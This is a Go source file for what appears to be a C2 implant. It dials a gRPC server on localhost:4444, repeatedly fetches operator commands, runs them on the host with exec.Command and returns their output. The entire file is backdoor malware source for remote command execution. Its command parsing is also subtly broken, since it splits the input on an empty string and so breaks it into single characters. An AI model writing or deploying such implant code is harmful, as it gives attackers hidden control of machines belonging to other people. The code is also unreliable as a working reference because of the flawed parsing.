package main

import (
	"c2/api/proto/api"
	"context"
	"fmt"
	"log"
	"os/exec"
	"strings"
	"time"

	"google.golang.org/grpc"
)

func main() {
	var (
		opts   []grpc.DialOption
		conn   *grpc.ClientConn
		err    error
		client api.ImplantClient
	)

	opts = append(opts, grpc.WithInsecure())
	if conn, err = grpc.NewClient(fmt.Sprintf("localhost:%d", 4444), opts...); err != nil {
		log.Fatalf("Failed to connect: %v", err)
	}
	defer conn.Close()
	client = api.NewImplantClient(conn)

	ctx := context.Background()

	for {
		req := new(api.Empty)
		cmd, err := client.FetchCommand(ctx, req)
		if err != nil {
			log.Fatalf("Failed to fetch command: %v", err)
		}

		if cmd.In == "" {
			time.Sleep(3 * time.Second)
			continue
		}

		tokens := strings.Split(cmd.In, "")
		var c *exec.Cmd
		if len(tokens) == 1 {
			c = exec.Command(tokens[0])
		} else {
			c = exec.Command(tokens[0], tokens[1:]...)
		}

		buf, err := c.CombinedOutput()
		if err != nil {
			log.Fatalf("Failed to execute command: %v", err)
		}

		cmd.Out += string(buf)
		client.SendOutput(ctx, cmd)
	}
}
